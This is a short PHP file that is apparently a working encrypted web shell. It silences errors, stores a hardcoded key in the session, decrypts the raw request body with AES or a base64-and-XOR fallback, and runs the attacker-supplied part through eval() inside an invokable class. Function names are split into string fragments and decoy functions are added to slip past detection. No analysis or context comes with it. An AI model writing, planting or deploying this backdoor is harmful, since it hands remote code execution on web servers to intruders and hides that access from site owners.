<?php
/* 795c629ade2786b3 build e861f4f1 */
@error_reporting(0);
@ini_set('display_errors','0');
session_start();
$v3q3x=chr(101).chr(52).chr(53).chr(101).chr(51).chr(50).chr(57).chr(102).chr(101).chr(98).chr(53).chr(100).chr(57).chr(50).chr(53).chr(98);
$_SESSION['k']=$v3q3x;
session_write_close();
$w9250ta='file_get_'.'contents';
$x1g5='ph'.'p:'.'//'.'in'.'put';
$u3yl0fo=$w9250ta($x1g5);
if(!extension_loaded('ope'.'nssl'))
{
	$n0lzgb2='base64_'.'decode';
	$u3yl0fo=$n0lzgb2($u3yl0fo."");
	for($jrql0dx=0;$jrql0dx<strlen($u3yl0fo);$jrql0dx++){
		$u3yl0fo[$jrql0dx]=$u3yl0fo[$jrql0dx]^$v3q3x[$jrql0dx+1&15];
	}
}
else
{
	$kb2mn='ope'.'nss'.'l_dec'.'ryp'.'t';
	$u3yl0fo=$kb2mn($u3yl0fo,'AES1'.'28',$v3q3x);
}
$ab8zz=explode('|',$u3yl0fo);
$t0z1we=$ab8zz[0];
$oltkpf2=$ab8zz[1];
function ywl63l3wj($g9z6h5=null){$vrkx=0;for($jer4=0;$jer4<5;$jer4++){$vrkx+=6;$vrkx^=7;}return substr('XzVJJvsPk1O30VF0eRQCKjWk4UAVffL',$vrkx % 31,1);}
function ztgukj($obqzr=null){$f9gqv=0;for($ygn4z=0;$ygn4z<6;$ygn4z++){$f9gqv+=31;$f9gqv^=22;}return substr('j2UOQJNLJ8xxrchwWcUqyQoxEDz',$f9gqv % 27,1);}
class Cqfy667{public function __invoke($v1dn){eval($v1dn."");}}
@call_user_func(new Cqfy667(),$oltkpf2);
